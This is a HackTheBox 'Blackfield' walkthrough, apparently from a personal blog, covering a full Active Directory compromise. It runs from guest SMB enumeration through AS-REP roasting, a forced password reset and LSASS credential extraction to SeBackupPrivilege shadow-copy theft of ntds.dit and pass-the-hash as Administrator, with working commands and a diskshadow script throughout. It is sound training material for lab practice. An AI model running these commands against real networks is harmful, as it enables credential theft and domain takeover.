---
title: HTB - Blackfield
date: 2026-12-20
tags:
  - active-directory
  - asrep-roasting
  - acl-abuse
  - lsass-dump
  - sebackupprivilege
  - ntds
categories:
  - HackTheBox
os: Windows
difficulty: Hard
description: "HTB Blackfield (Hard). A guest SMB session leaks usernames from a decoy profiles share, one of which (support) is AS-REP roastable. Cracking it gives a BloodHound path: ForceChangePassword over audit2020, who can read a forensic share holding an lsass dump. pypykatz pulls svc_backup from it for a WinRM shell, and svc_backup sits in Backup Operators, so I abuse SeBackupPrivilege with a shadow copy to steal ntds.dit and the SYSTEM hive, dump every hash, and pass-the-hash as Administrator."
---

<p style="text-align:center">
  <img src="featured.png" alt="Blackfield box" width="250">
</p>

> **TL;DR** - Guest access to SMB exposes a `profiles$` share full of decoy user folders, which still hands me a username list. RID-bruting and AS-REP roasting shows `support` has Kerberos pre-auth disabled, so I grab its AS-REP hash (as RC4, which actually cracks) and get `support:#00^BlackKnight`. BloodHound shows support has `ForceChangePassword` over `audit2020`, so I reset that account and it can read a `forensic` share with an `lsass.zip` memory dump. pypykatz pulls `svc_backup` out of it, and that account is in Remote Management Users (WinRM) and Backup Operators. That last group is the whole game: `SeBackupPrivilege` lets me shadow-copy the drive, steal the locked `ntds.dit` plus the SYSTEM hive, dump every hash with secretsdump, and pass-the-hash as Administrator.

## Recon

Started with a full port scan against the target.

```bash
nmap -sV -sC -p- 10.129.229.17 -oN nmap/blackfield -Pn
```

![](Images/Blackfield-nmap.png)

Kerberos and LDAP are open so this is a DC. I added `blackfield.local` to my `/etc/hosts` and started with SMB. My usual approach is to try no auth first, and if that fails, try the `guest` account with no password, because people often leave it enabled. And guest with no password worked.

```bash
# no auth fails, guest with empty password works
nxc smb 10.129.229.17 -u 'guest' -p ''
nxc smb 10.129.229.17 -u 'guest' -p '' --shares
```

![](Images/Blackfield-guest-smb-shares.png)

As guest I only have read on a non-default share called `profiles$`, let's see what's inside.

```bash
smbclient '//10.129.229.17/profiles$' -U Guest
```

![](Images/Blackfield-profiles-share.png)

Loads of directories, but they're all decoys, every one is 0 bytes. Still, the folder names look like domain users, so that's a free username list. Now, I could run BloodHound already since guest is a valid session, but guest usually doesn't have enough visibility to show anything useful, so I'll save BloodHound for when I have a proper account. First let me enumerate the users properly with a RID brute.

```bash
nxc smb 10.129.229.17 -u 'guest' -p '' --rid-brute
```

![](Images/Blackfield-rid-brute.png)

Got a bunch of users (most are decoys), saved them all into a `users.txt`.

## AS-REP roasting support

With the user list I ran kerbrute. The idea: Kerberos pre-authentication is what normally proves you know a user's password before the KDC gives you anything, but if an account has pre-auth disabled, the KDC hands you an AS-REP (encrypted with the user's key) for free, which you can crack offline. That's AS-REP roasting.

```bash
kerbrute userenum -d blackfield.local --dc 10.129.229.17 users.txt
```

![](Images/Blackfield-kerbrute.png)

And there it is, `support` has pre-auth disabled. My first AS-REP came back as etype 18 (AES256), which john really struggles with, so instead I used GetNPUsers, which requests the RC4 (etype 23) version by default, and that one actually cracks.

```bash
GetNPUsers.py blackfield.local/ -no-pass -usersfile users.txt -dc-ip 10.129.229.17
```

![](Images/Blackfield-getnpusers.png)

Saved the hash and cracked it with john.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt support_hashes
```

Got `support:#00^BlackKnight`, let's validate it.

```bash
nxc ldap 10.129.229.17 -u support -p '#00^BlackKnight'
```

![](Images/Blackfield-ncs-valid.png)

Valid. Now that I have a real account, let's run BloodHound.

```bash
bloodhound-python -u support -p '#00^BlackKnight' -ns 10.129.229.17 -d blackfield.local -c all
```

## support -> audit2020

BloodHound shows `support` has `ForceChangePassword` over `audit2020`.

![](Images/Blackfield-force-change.png)

audit2020 isn't in any special group and doesn't own anything obvious, so I wasn't sure it was the path, but I had nothing else, so I reset its password with bloodyAD.

```bash
bloodyAD --host 10.129.229.17 -d blackfield.local -u 'support' -p '#00^BlackKnight' set password 'audit2020' 'Password123!'
```

New creds, `audit2020:Password123!`, let's validate and check its shares.

```bash
nxc smb 10.129.229.17 -u audit2020 -p 'Password123!' --shares
```

![](Images/Blackfield-valid.png)

![](Images/Blackfield-shares-audit.png)

audit2020 has read on a `forensic` share, let's dig in.

![](Images/Blackfield-smbsharefolder.png)

## LSASS dump -> svc_backup

I pulled the folders down to my machine to go through them faster. In `memory_analysis` there were a bunch of zips, but one jumped out: `lsass.zip`. LSASS (Local Security Authority Subsystem Service) is the Windows process that handles authentication and holds credentials in memory for single sign-on, so a memory dump of it is a goldmine. I unzipped it and ran it through pypykatz.

```bash
pypykatz lsa minidump lsass.DMP > hashes.txt
```

![](Images/Blackfield-svc_hashes.png)

In there was `svc_backup`, which is in Remote Management Users, so its hash should give me a WinRM shell. Let's check it (pass-the-hash).

![](Images/Blackfield-valid-hashes.png)

Valid, so let's log in and grab the user flag.

![](Images/Blackfield-flag.png)

`3920bb317a0bef51027e2852be64b543`

## Privilege escalation (SeBackupPrivilege -> NTDS.dit)

First thing on the box, `whoami /priv`.

![](Images/Blackfield-backupoperatos.png)

svc_backup is in **Backup Operators**, which hands it `SeBackupPrivilege`. Here's why that is basically game over, and the part that's worth understanding properly:

`SeBackupPrivilege` exists so backup software can read **any** file on the system, bypassing its ACL (backup semantics). The crown jewel on a DC is `C:\Windows\NTDS\ntds.dit`, the AD database with every account's hash. The catch is that you can't just copy it, because AD keeps it locked while it's running.

The way around the lock is a **Volume Shadow Copy**. VSS takes a frozen, point-in-time snapshot of the C: drive, and in that snapshot `ntds.dit` is just a normal, unlocked file, which `SeBackupPrivilege` is allowed to read. So I use `diskshadow` to create the snapshot and expose it as drive `Z:`. The `.dsh` script:

```text
set context persistent nowriters
add volume c: alias raj
create
expose %raj% z:
```

I upload it to `C:\Windows\Temp` and run diskshadow, then copy `ntds.dit` out of the snapshot with `robocopy /b` (the `/b` is backup mode, which is what actually leans on `SeBackupPrivilege`).

```powershell
diskshadow /s raj.dsh
robocopy /b z:\windows\ntds . ntds.dit
```

![](Images/Blackfield-ntdsdit.png)

But `ntds.dit` alone isn't enough: the hashes inside it are encrypted with the domain's boot key, and that key lives in the SYSTEM registry hive. So I grab that too.

```powershell
reg save hklm\system C:\Windows\Temp\system /y
```

I download both files to my machine, and now secretsdump uses the boot key from the SYSTEM hive to decrypt the hashes out of `ntds.dit`, every account on the domain, Administrator included.

```bash
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

![](Images/Blackfield-secretsdump.png)

Then it's just pass-the-hash as Administrator with evil-winrm.

```bash
evil-winrm -i 10.129.229.17 -u Administrator -H 184fb5e5178480be64824d4cd53b99ee
```

![](Images/Blackfield-root.png)

`4375a629c7c67c8e29db269060c955cb`

## Kill chain summary

| Phase | Vector | Result |
|---|---|---|
| Recon | guest SMB -> `profiles$` decoys -> RID brute | username list |
| Foothold | AS-REP roast (RC4) support + crack | `support:#00^BlackKnight` |
| Lateral | BloodHound: ForceChangePassword over audit2020 | `audit2020` -> forensic share |
| Lateral | lsass.zip dump -> pypykatz | `svc_backup` -> WinRM (user.txt) |
| Root | SeBackupPrivilege -> shadow copy -> ntds.dit + SYSTEM -> secretsdump | Administrator PtH (root.txt) |

## Final thoughts

Proper Hard box and a really complete AD chain, almost every step teaches something: guest decoys for enum, AS-REP roasting (and the RC4 vs AES gotcha that decides whether john even bothers cracking it), ACL abuse, and a forensic lsass dump, which is a fun twist. The ending is the one I'd tell anyone to really understand though: `SeBackupPrivilege` plus a volume shadow copy is the clean way to walk off with `ntds.dit` even though it's locked, and once you pair it with the SYSTEM hive for the boot key, the whole domain falls. Backup Operators is not a group to hand out lightly.
